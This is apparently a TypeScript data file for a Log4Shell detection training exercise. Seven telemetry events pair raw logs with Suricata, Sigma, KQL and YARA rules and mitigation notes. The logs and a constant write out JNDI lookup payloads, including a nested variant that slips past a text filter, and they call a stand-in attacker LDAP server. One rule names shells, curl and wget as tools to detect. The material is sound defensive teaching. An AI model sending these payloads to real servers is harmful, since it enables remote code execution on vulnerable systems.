import type { TelemetryEvent } from '../types';

/** The nested form of the lookup. The address belongs to a range reserved for documentation (RFC 5737). */
const NESTED = '${${lower:j}ndi:ldap://198.51.100.42:1389/a}';

export const LOG4SHELL_TELEMETRY: TelemetryEvent[] = [
  {
    id: 'log4j-evt-1',
    no: 1,
    stageIndex: 1,
    timestamp: '00:00.000',
    sourceNodeId: 'attacker',
    targetNodeId: 'edge_gw',
    sourceLabel: 'Attacker (198.51.100.42)',
    targetLabel: 'EDGE-GW-02 (Nginx)',
    sourceType: 'SERVER_LOG',
    protocolOrEventId: 'Nginx access log',
    shortAction: 'PLAIN TEXT REFUSED',
    info: 'Request 1 carries the plain text ${jndi:ldap:// in the header X-Api-Version. The text filter of EDGE-GW-02 answers with 403',
    sizeOrCode: 'HTTP 403',
    severity: 'MEDIUM',
    mitreId: 'T1190',
    explanation:
      'The gateway compares the header with one fixed text and refuses an exact match. The default Nginx log format does not contain this header. The log line below needs a custom log_format that ends with "$http_x_api_version".',
    rawLog: `198.51.100.42 - - [28/Dec/2021:09:54:41 +0000] "GET /api/v2/health HTTP/1.1" 403 153 "-" "curl/7.79.1" "\${jndi:ldap://198.51.100.42:1389/a}"`,
    detectionRule: {
      type: 'SURICATA',
      title: 'Plain Log4j lookup text in an HTTP header',
      ruleCode: `alert http any any -> $HTTP_SERVERS any (msg:"LOCAL Log4j lookup text in HTTP header"; flow:established,to_server; http.header; content:"|24 7b|jndi|3a|"; nocase; reference:cve,2021-44228; classtype:web-application-attack; sid:1000101; rev:1;)`,
      mitigation:
        'Use it to count scans. It matches only the literal text, like the public rule ET 2034647. The sensor must see the decrypted request before the text filter works, because the gateway refuses request 1 and does not pass it on.',
    },
  },
  {
    id: 'log4j-evt-2',
    no: 2,
    stageIndex: 1,
    timestamp: '00:19.380',
    sourceNodeId: 'edge_gw',
    targetNodeId: 'app_jvm',
    sourceLabel: 'EDGE-GW-02 (Nginx)',
    targetLabel: 'APP-JVM-01 (port 8080)',
    sourceType: 'SERVER_LOG',
    protocolOrEventId: 'Nginx access log',
    shortAction: 'NESTED TEXT PASSES',
    info: 'Request 2 hides the letter j in a second lookup, ${${lower:j}ndi:. The filter finds no match, and the request reaches APP-JVM-01',
    sizeOrCode: 'HTTP 200',
    severity: 'HIGH',
    mitreId: 'T1190',
    explanation:
      'Log4j replaces the inner lookup first, so ${lower:j} becomes the letter j. The text that the filter looks for exists only later, inside the server. CISA advisory AA21-356A warns that there are many ways to disguise this text. Nginx writes its log line at the end of a request, so this line is one second younger than the arrival of the request and stands after the LDAP connection.',
    rawLog: `198.51.100.42 - - [28/Dec/2021:09:55:01 +0000] "GET /api/v2/health HTTP/1.1" 200 41 "-" "curl/7.79.1" "${NESTED}"`,
    detectionRule: {
      type: 'SURICATA',
      title: 'Nested lookup text in an HTTP header',
      ruleCode: `alert http any any -> $HTTP_SERVERS any (msg:"LOCAL nested lookup in HTTP header"; flow:established,to_server; http.header; content:"|24 7b|"; content:"|24 7b|"; distance:0; within:20; reference:cve,2021-44228; classtype:web-application-attack; sid:1000102; rev:1;)`,
      mitigation:
        'Two openings "${" close together are rare in a header. The OWASP Core Rule Set published rule 1005 for this case in December 2021 (today: rule 944150), but it was not enabled on this gateway. Behind the gateway the source address is the gateway itself, so the rule accepts any source.',
    },
  },
  {
    id: 'log4j-evt-3',
    no: 3,
    stageIndex: 2,
    timestamp: '00:19.412',
    sourceNodeId: 'java_proc',
    targetNodeId: 'attacker',
    sourceLabel: 'java, PID 4418 (10.20.40.22)',
    targetLabel: 'Attacker, LDAP port 1389',
    sourceType: 'NETWORK',
    protocolOrEventId: 'Zeek conn.log and ldap_search.log',
    shortAction: 'LDAP TO THE INTERNET',
    info: 'APP-JVM-01 opens an LDAP connection to 198.51.100.42, port 1389, less than a second after the request',
    sizeOrCode: 'TCP 1389',
    severity: 'CRITICAL',
    mitreId: 'T1190',
    explanation:
      'JndiLookup asked the server named in the header for the object "a". Zeek recognises LDAP by its content, so the unusual port does not hide it. The attributes of the answer are not in these logs; they are visible only in a packet capture. The sample shows how a current Zeek records this traffic. The field names exist from version 6.2 on. In 2021 Zeek needed an extra package to understand LDAP.',
    rawLog: `# conn.log (shortened, format of Zeek 6.2 and later, written when the connection ends)
{"ts":1640685300.412,"uid":"CQ3xYb2kLmT0a1","id.orig_h":"10.20.40.22","id.orig_p":49712,"id.resp_h":"198.51.100.42","id.resp_p":1389,"proto":"tcp","service":"ldap_tcp"}
# ldap_search.log (shortened, written when the search is answered)
{"ts":1640685300.436,"uid":"CQ3xYb2kLmT0a1","id.orig_h":"10.20.40.22","id.resp_h":"198.51.100.42","id.resp_p":1389,"scope":"base","base_object":"a","result_count":1,"result":"success"}`,
    detectionRule: {
      type: 'SIGMA',
      title: 'Application server speaks LDAP with an address outside the company',
      ruleCode: `title: LDAP From the Application Network to an External Address
status: experimental
logsource:
  product: zeek
  service: conn
detection:
  selection:
    id.orig_h|cidr: '10.20.40.0/24'
    service|contains: ldap
  internal:
    id.resp_h|cidr: '10.0.0.0/8'
  condition: selection and not internal
level: high`,
      mitigation:
        'Match the protocol, not the port, because the attacker chooses the port. A server that needs a directory should reach only the known directory servers.',
    },
  },
  {
    id: 'log4j-evt-4',
    no: 4,
    stageIndex: 3,
    timestamp: '00:19.655',
    sourceNodeId: 'java_proc',
    targetNodeId: 'attacker',
    sourceLabel: 'java, PID 4418 (10.20.40.22)',
    targetLabel: 'Attacker, HTTP port 8888',
    sourceType: 'NETWORK',
    protocolOrEventId: 'Zeek http.log',
    shortAction: 'CLASS FILE DOWNLOAD',
    info: 'Java 8u181 downloads /Job.class from 198.51.100.42, port 8888, the address named in the LDAP answer',
    sizeOrCode: 'HTTP 200',
    severity: 'CRITICAL',
    mitreId: 'T1190',
    explanation:
      'The LDAP answer named a class and, in the attribute javaCodeBase, the web address where it lies. Java up to 8u190 follows such an address. From 8u191 on it refuses by default, and an attacker needs a different way.',
    rawLog: `# http.log (shortened)
{"ts":1640685300.655,"uid":"CbN7pQ1sVd93Fe","id.orig_h":"10.20.40.22","id.orig_p":49714,"id.resp_h":"198.51.100.42","id.resp_p":8888,"method":"GET","host":"198.51.100.42:8888","uri":"/Job.class","user_agent":"Java/1.8.0_181","response_body_len":1274,"status_code":200}`,
    detectionRule: {
      type: 'SIGMA',
      title: 'Java downloads a class file from an address outside the company',
      ruleCode: `title: Class File Download by a Java Process
status: experimental
logsource:
  product: zeek
  service: http
detection:
  selection:
    id.orig_h|cidr: '10.20.40.0/24'
    user_agent|startswith: 'Java/'
    uri|endswith: '.class'
  internal:
    id.resp_h|cidr: '10.0.0.0/8'
  condition: selection and not internal
level: high`,
      mitigation:
        'Servers should load software only from an internal repository. Block other outbound HTTP, and update Java, which closes this direct way.',
    },
  },
  {
    id: 'log4j-evt-5',
    no: 5,
    stageIndex: 3,
    timestamp: '00:20.150',
    sourceNodeId: 'java_proc',
    targetNodeId: 'sensors',
    sourceLabel: 'java, PID 4418',
    targetLabel: 'auditd on APP-JVM-01',
    sourceType: 'LINUX_AUDIT',
    protocolOrEventId: 'auditd SYSCALL and EXECVE',
    shortAction: 'JAVA STARTS A SHELL',
    info: 'The downloaded class runs inside java and starts /bin/sh -c id with the rights of the service account, UID 1001',
    sizeOrCode: 'PID 5102',
    severity: 'CRITICAL',
    mitreId: 'T1059.004',
    explanation:
      'Syscall 59 is execve. The record contains only the number of the parent process, ppid=4418. That this number belongs to java must be added from the process list or by the collecting tool. A billing service has no reason to start a shell.',
    rawLog: `type=SYSCALL msg=audit(1640685301.150:90412): arch=c000003e syscall=59 success=yes exit=0 a0=7f3a5c0021b0 a1=7f3a5c0021f0 a2=7ffd1e7a3c58 a3=8 items=2 ppid=4418 pid=5102 auid=4294967295 uid=1001 gid=1001 euid=1001 suid=1001 fsuid=1001 egid=1001 sgid=1001 fsgid=1001 tty=(none) ses=4294967295 comm="sh" exe="/usr/bin/dash" key="exec"
type=EXECVE msg=audit(1640685301.150:90412): argc=3 a0="/bin/sh" a1="-c" a2="id"`,
    detectionRule: {
      type: 'SIGMA',
      title: 'Java starts a shell or a download tool',
      ruleCode: `title: Java Starts a Shell or a Download Tool
status: experimental
# Same idea as SigmaHQ rule d292e0af-9a18-420c-9525-ec0ac3936892
logsource:
  category: process_creation
  product: linux
detection:
  selection:
    ParentImage|endswith: '/java'
    Image|endswith:
      - '/sh'
      - '/dash'
      - '/bash'
      - '/curl'
      - '/wget'
  condition: selection
level: high`,
      mitigation:
        'The rule needs events that contain the path of the parent process, for example from Sysmon for Linux. Isolate the server and save its memory before it is rebuilt.',
    },
  },
  {
    id: 'log4j-evt-6',
    no: 6,
    stageIndex: 4,
    timestamp: '25:07.000',
    sourceNodeId: 'java_proc',
    targetNodeId: 'egress_fw',
    sourceLabel: 'java, PID 4418 (10.20.40.22)',
    targetLabel: 'FW-EGRESS-01',
    sourceType: 'NETWORK',
    protocolOrEventId: 'Linux netfilter log',
    shortAction: 'OUTBOUND DENIED',
    info: 'FW-EGRESS-01 now denies new outbound connections by default. A further lookup of the old process is dropped',
    sizeOrCode: 'DROP',
    severity: 'MEDIUM',
    mitreId: 'T1190',
    explanation:
      'The vulnerable library still runs at this moment, but its question no longer reaches the attacker. The rule does not list ports. It drops everything that is not expressly allowed.',
    rawLog: `Dec 28 10:19:48 FW-EGRESS-01 kernel: EGRESS-DENY IN=eth1 OUT=eth0 MAC=02:00:0a:14:28:01:02:00:0a:14:28:16:08:00 SRC=10.20.40.22 DST=198.51.100.42 LEN=60 TOS=0x00 PREC=0x00 TTL=63 ID=31877 DF PROTO=TCP SPT=50318 DPT=1389 WINDOW=64240 RES=0x00 SYN URGP=0`,
    detectionRule: {
      type: 'KQL',
      title: 'Denied outbound connections of the application network',
      ruleCode: `Syslog
| where SyslogMessage has "EGRESS-DENY" and SyslogMessage has "SRC=10.20.40."
| extend Target = extract(@"DST=([0-9.]+)", 1, SyslogMessage), Port = extract(@"DPT=([0-9]+)", 1, SyslogMessage)
| summarize Attempts = count() by Target, Port, bin(TimeGenerated, 1h)`,
      mitigation:
        'Every hit is worth a look: a server that suddenly wants to reach an unknown address is either misconfigured or compromised.',
    },
  },
  {
    id: 'log4j-evt-7',
    no: 7,
    stageIndex: 4,
    timestamp: '23:34:41.431',
    sourceNodeId: 'edge_gw',
    targetNodeId: 'app_jvm',
    sourceLabel: 'EDGE-GW-02 (Nginx)',
    targetLabel: 'APP-JVM-01, java PID 6230',
    sourceType: 'SERVER_LOG',
    protocolOrEventId: 'Application log, log4j-core 2.17.1',
    shortAction: 'ONLY WRITTEN DOWN',
    info: 'On the rebuilt server the same header is written to the log character by character. No connection follows',
    sizeOrCode: '2.17.1',
    severity: 'INFO',
    mitreId: 'T1190',
    explanation:
      'The new process only writes the header down. This line alone does not prove the repair, because Log4j 2.14.1 also leaves the text unchanged when the lookup fails, for example at the firewall. The proof is that this request causes no new EGRESS-DENY entry on FW-EGRESS-01, while the old process caused one, and that log4j-core 2.17.1 is the version that is running.',
    rawLog: `2021-12-29 09:29:22,431 WARN  [http-nio-8080-exec-3] c.e.billing.VersionFilter - Unsupported X-Api-Version: ${NESTED}`,
    detectionRule: {
      type: 'YARA',
      title: 'Archives that contain an old log4j-core, by file name',
      ruleCode: `rule Old_Log4j_Core_Inside_Archive
{
  meta:
    description = "Fat JAR or WAR that lists log4j-core 2.0 to 2.17.0 as an inner file"
    note = "Also reports 2.3.2 and 2.12.4, the fixed versions for Java 6 and 7"
  strings:
    $a = /log4j-core-2\\.([0-9]|1[0-6])(\\.[0-9]{1,2})?(-beta9|-rc[12])?\\.jar/
    $b = "log4j-core-2.17.0.jar"
  condition:
    uint32(0) == 0x04034b50 and any of them
}`,
      mitigation:
        'Search all servers and build servers. The rule finds only archives that contain log4j-core as an inner file. It does not find log4j-core-2.14.1.jar itself in a folder, because a file does not contain its own name: search for such files by file name. It also misses copies that were merged into another JAR without the original file name, so also compare the list of dependencies.',
    },
  },
];
